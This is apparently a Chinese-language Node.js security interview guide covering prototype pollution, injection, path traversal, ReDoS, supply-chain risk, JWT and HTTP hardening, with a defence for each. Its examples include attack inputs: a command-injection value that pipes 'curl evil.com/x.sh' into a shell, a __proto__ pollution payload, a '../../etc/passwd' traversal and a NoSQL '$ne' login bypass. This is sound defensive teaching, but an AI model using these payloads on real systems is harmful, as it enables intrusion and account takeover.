# Node.js 安全：注入、原型链污染与依赖风险

> Node 后端安全的考点和 Java/Go 有交集，但**原型链污染**、**npm 供应链**、**ReDoS** 是 JS 生态特有的，也是面试区分度最高的部分。

## 1. 原型链污染（Prototype Pollution）

JS 特有的一类高危漏洞：攻击者通过 `__proto__`、`constructor`、`prototype` 这些特殊键，污染 `Object.prototype`，从而影响**所有对象**。

```js
// 一个看似无害的深合并函数
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] = target[key] || {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// 攻击者传入这样的 JSON
const payload = JSON.parse('{"__proto__": {"isAdmin": true}}');
merge({}, payload);

// 之后所有对象都"继承"了 isAdmin
console.log({}.isAdmin);            // true
if (someUser.isAdmin) { /* 越权 */ }
```

危害不止于越权：污染 `Object.prototype.shell` 之类的字段，配合某些库的选项读取逻辑，可以升级为**远程代码执行**。历史上 lodash、jQuery、minimist 等都爆过这类 CVE。

### 防御手段

```js
// 1. 合并/赋值时过滤危险键
const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
if (FORBIDDEN.has(key)) continue;

// 2. 用无原型对象存储外部数据
const safe = Object.create(null);
safe.__proto__ = 'x';               // 只是一个普通属性，不会污染原型
console.log(Object.getPrototypeOf(safe));   // null

// 3. 用 Map 而不是普通对象做键值存储
const store = new Map();

// 4. 冻结原型（启动时执行，注意可能影响某些依赖库）
Object.freeze(Object.prototype);

// 5. 用 JSON Schema 校验请求体，只保留白名单字段（Fastify / ajv 内置）
```

> 注意 `JSON.parse` 本身**不会**触发污染——它产生的是普通属性。风险出现在后续用递归合并、`lodash.set`、按路径赋值等操作处理这个对象时。

## 2. 命令注入

```js
// ❌ 用户输入拼进 shell 命令
exec(`convert ${userFile} out.png`);
// userFile = "a.jpg; curl evil.com/x.sh | sh"

// ✅ 用数组参数，不经过 shell
execFile('convert', [userFile, 'out.png']);

// ✅ spawn 同理，且不要开 shell: true
spawn('convert', [userFile, 'out.png'], { shell: false });
```

实在需要 shell 特性时，对参数做严格白名单校验（只允许 `[\w.-]+` 之类），**不要试图用转义解决**。

## 3. 路径穿越（Path Traversal）

```js
// ❌ 用户可以传 ../../etc/passwd
app.get('/file', (req, res) => {
  res.sendFile(path.join(UPLOAD_DIR, req.query.name));
});

// ✅ 解析成绝对路径后校验前缀
const target = path.resolve(UPLOAD_DIR, req.query.name);
if (!target.startsWith(path.resolve(UPLOAD_DIR) + path.sep)) {
  return res.status(400).end('非法路径');
}
```

注意 `path.join` **不会**阻止穿越（它会正常解析 `..`），必须自己做前缀校验。另外要防住 URL 编码的 `%2e%2e%2f` 和空字节 `\0` 截断。

## 4. ReDoS（正则表达式拒绝服务）

某些正则在特定输入下会**指数级回溯**，一个请求就能把事件循环卡死几十秒——这是单线程 Node 的致命弱点。

```js
// 危险正则：嵌套量词
const re = /^(a+)+$/;
re.test('aaaaaaaaaaaaaaaaaaaaaaaaaaaaX');   // 回溯爆炸，CPU 100%

// 常见的危险模式
/(\w+\s?)*$/       // 邮箱、URL 校验里很常见
/^(\d+)*$/
```

防御：

| 手段 | 说明 |
|------|------|
| 避免嵌套量词 | `(a+)+`、`(a*)*`、`(a|a)*` 这类结构 |
| 限制输入长度 | 校验前先判断长度上限，成本最低、最有效 |
| 用线性时间引擎 | Google 的 [re2](https://github.com/uhop/node-re2)，不支持回溯，天然免疫 |
| 静态扫描 | ESLint 插件 `eslint-plugin-security`、`safe-regex` |

## 5. 注入类：SQL / NoSQL

```js
// ❌ 字符串拼接
db.query(`SELECT * FROM users WHERE name = '${name}'`);

// ✅ 参数化查询
db.query('SELECT * FROM users WHERE name = ?', [name]);
```

NoSQL 有 JS 特有的变体——**操作符注入**：

```js
// 前端传 { "password": { "$ne": null } }
await User.findOne({ username, password });   // 条件恒真，直接登录成功
```

防御：校验类型（确保是字符串而不是对象）、用 mongoose 的 schema 强类型、开启 `mongo-sanitize` 之类的过滤。

## 6. 依赖与供应链安全

npm 生态是攻击面最大的地方：一个应用动辄上千个间接依赖。

| 风险 | 说明 |
|------|------|
| **恶意包** | typosquatting（`crossenv` 冒充 `cross-env`）、包被转手后植入后门 |
| **install 脚本** | `preinstall` / `postinstall` 在安装时就执行任意代码 |
| **已知漏洞** | 依赖里带着未修复的 CVE |
| **依赖混淆** | 私有包名被抢注到公共 registry，优先级搞错就拉到了攻击者的包 |

实践清单：

```bash
npm audit                          # 扫描已知漏洞
npm audit fix                      # 自动升级修复（注意 breaking change）
npm ci                             # CI 中用 ci 而不是 install，严格按 lockfile 安装
npm install --ignore-scripts       # 禁止安装期脚本（生产构建推荐）
npm config set ignore-scripts true # 全局配置
```

```json
{
  "overrides": { "vulnerable-pkg": "1.2.3" }
}
```

其他措施：锁定 registry 地址、私有包加 scope（`@company/xxx`）、CI 接入 Snyk / Dependabot、发布前用 `npm publish --dry-run` 确认打包内容、定期人工审查新增依赖。

## 7. 认证与密钥

### JWT 常见坑

| 坑 | 说明 |
|----|------|
| 接受 `alg: none` | 校验时必须**显式指定算法**：`jwt.verify(token, key, { algorithms: ['HS256'] })` |
| 混淆 HS256 / RS256 | 攻击者用公钥作为 HMAC 密钥伪造签名，同样靠显式指定算法防御 |
| 密钥太弱 | HMAC 密钥至少 32 字节随机值 |
| 无法撤销 | JWT 一旦签发就有效到过期；需要登出/封禁能力时要配合黑名单或短期 token + refresh |
| 把敏感信息放 payload | payload 只是 base64，**没有加密**，任何人可解 |

### 密码存储

```js
// 用 bcrypt / scrypt / argon2，绝不要用 md5 / sha1
const argon2 = require('argon2');
const hash = await argon2.hash(password);
await argon2.verify(hash, input);

// 内置 scrypt 也可以，注意用异步版本避免阻塞事件循环
const crypto = require('node:crypto');
crypto.scrypt(password, salt, 64, (err, derivedKey) => { /* ... */ });
```

### 时序攻击

比较 token、签名、验证码时用固定时间比较：

```js
crypto.timingSafeEqual(Buffer.from(a), Buffer.from(b));   // 长度不同会抛错，需先判断
```

### 密钥管理

不要硬编码，不要提交到仓库，不要打进日志。用环境变量或密钥管理服务，日志输出前统一脱敏：

```js
const REDACT = ['password', 'token', 'authorization', 'cookie', 'idCard', 'phone'];
// pino 内置支持
const logger = require('pino')({ redact: { paths: REDACT, censor: '[REDACTED]' } });
```

## 8. HTTP 层防护

```js
const helmet = require('helmet');
app.use(helmet());     // 一次性设置一组安全响应头
```

| 响应头 | 作用 |
|--------|------|
| `Content-Security-Policy` | 限制脚本来源，缓解 XSS |
| `X-Content-Type-Options: nosniff` | 禁止浏览器猜测 MIME 类型 |
| `Strict-Transport-Security` | 强制 HTTPS |
| `X-Frame-Options` / CSP frame-ancestors | 防点击劫持 |
| 移除 `X-Powered-By` | 不暴露技术栈 |

### CORS 不要用通配

```js
// ❌ 反射任意 Origin + 允许携带凭证，等于没有同源保护
app.use(cors({ origin: true, credentials: true }));

// ✅ 白名单
const allowed = new Set(['https://app.example.com']);
app.use(cors({
  origin: (origin, cb) => cb(null, !origin || allowed.has(origin)),
  credentials: true,
}));
```

### CSRF

前后端分离 + `Authorization` 头携带 token 时天然免疫；用 Cookie 会话则必须防护：`SameSite=Lax/Strict` + CSRF token 双重校验。

```js
res.cookie('sid', value, { httpOnly: true, secure: true, sameSite: 'lax' });
```

### XSS

服务端渲染时对输出转义（模板引擎默认转义，`<%- %>` 这类"原样输出"语法要格外小心）；接口返回 JSON 时确保 `Content-Type: application/json`，避免被当 HTML 解析。

## 9. 拒绝服务防护

| 攻击面 | 防护 |
|--------|------|
| 超大请求体 | `express.json({ limit: '100kb' })`；文件上传单独限制大小与数量 |
| 慢速攻击（Slowloris） | `server.headersTimeout`、`server.requestTimeout`（Node 18+ 默认 300s，可调小） |
| 无限缓冲 | 自定义协议解析要有**最大帧长**校验，见 [Buffer 粘包处理](buffer.md#7-tcp-粘包与拆包) |
| 高频请求 | 限流（令牌桶 / 滑动窗口），实现见 [Redis 限流](../redis/rate-limit.md) |
| 大 JSON 解析 | 限制体积 + 深度；超大 JSON 的 `parse` 会长时间阻塞事件循环 |
| 正则回溯 | 见上文 ReDoS |

```js
const server = http.createServer(app);
server.headersTimeout = 10_000;     // 读完请求头的时限
server.requestTimeout = 30_000;     // 读完整个请求的时限
server.keepAliveTimeout = 65_000;   // 要略大于上游 LB 的空闲超时，避免竞态导致 502
```

## 10. 运行时加固

```bash
# 生产环境
NODE_ENV=production node app.js     # 很多框架据此关闭详细错误页与调试信息

# 不要用 root 运行；容器里显式指定非 root 用户
USER node

# 权限模型（Node 20 引入，较新版本中为 --permission）：限制文件与子进程能力
node --permission --allow-fs-read=/app --allow-fs-write=/app/tmp app.js
```

其他要点：不要把 `--inspect` 端口暴露到公网（等于把整个进程的 RCE 权限交出去）、生产镜像不要带源码 map 与开发依赖、错误响应不返回堆栈。

## 11. 安全 Checklist

```
输入侧：
 1. [ ] 所有外部输入都经过 schema 校验（类型 + 长度 + 白名单）
 2. [ ] 深合并 / 按路径赋值过滤 __proto__、constructor、prototype
 3. [ ] SQL 参数化查询，NoSQL 防操作符注入
 4. [ ] 命令执行用 execFile/spawn 数组参数
 5. [ ] 文件路径做绝对路径前缀校验
 6. [ ] 正则无嵌套量词，输入有长度上限

认证与数据：
 7. [ ] 密码用 argon2/bcrypt/scrypt
 8. [ ] JWT 显式指定算法，密钥足够强
 9. [ ] 敏感比较用 timingSafeEqual
10. [ ] 日志脱敏，密钥走配置中心/环境变量

传输与响应：
11. [ ] 全站 HTTPS + HSTS
12. [ ] helmet 安全响应头，CORS 白名单
13. [ ] Cookie 设置 httpOnly + secure + sameSite
14. [ ] 错误响应不含堆栈与内部信息

依赖与运行时：
15. [ ] CI 中 npm audit / Snyk 扫描
16. [ ] npm ci + lockfile，安装禁用脚本
17. [ ] 非 root 运行，最小化镜像
18. [ ] 请求体大小、超时、限流全部配置
19. [ ] inspector 端口不对外
```

## 12. 高频追问速答

**Q：原型链污染为什么是 Node 特有的？**
它源于 JS 的原型继承机制：任何对象都能通过 `__proto__` 访问到 `Object.prototype`，而这个对象是全局共享的。其他语言没有这种「改一个对象影响所有对象」的路径。

**Q：`JSON.parse` 安全吗？**
解析本身安全（不执行代码，`__proto__` 只是普通属性），但要注意两点：解析超大 JSON 会阻塞事件循环；解析结果后续若进入递归合并逻辑，就可能触发原型链污染。

**Q：`eval` / `new Function` / `vm` 模块能用来跑不可信代码吗？**
`eval` 和 `new Function` 绝对不行。`vm` 模块**也不是安全沙箱**（官方文档明确声明），能通过 `constructor` 链逃逸。真要执行不可信代码，用独立进程 + 容器 + seccomp，或专门的沙箱方案（isolated-vm、WASM）。

**Q：怎么防止依赖被投毒？**
锁 lockfile 并在 CI 用 `npm ci`；安装禁用脚本；私有包用 scope 且配置 registry 优先级；定期审计；关键项目考虑内网镜像 + 人工准入。

**Q：Node 的权限模型能做什么？**
Node 20 引入的实验性能力，可以在进程级限制文件读写、子进程创建、worker 创建等，粒度类似 Deno 的权限系统。适合作为纵深防御的一层，但目前不能替代容器隔离。

## 相关文档

| 文档 | 关系 |
|------|------|
| [Buffer 与二进制处理](buffer.md) | allocUnsafe 信息泄露、超大帧 DoS |
| [多进程与 cluster](process-cluster.md) | 子进程创建的注入风险 |
| [中间件与洋葱模型](middleware.md) | 鉴权、CORS、限流中间件 |
| [性能分析与线上排查](performance.md) | ReDoS 造成的 CPU 打满如何定位 |
| [Redis 限流](../redis/rate-limit.md) | 限流算法的具体实现 |

## 参考资料

- [OWASP Node.js Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html)
- [Node.js 官方文档 - Security best practices](https://nodejs.org/en/learn/getting-started/security-best-practices)
- [Node.js 官方文档 - Permission Model](https://nodejs.org/api/permissions.html)
- [Snyk - Prototype Pollution 漏洞库](https://security.snyk.io/vuln/npm)
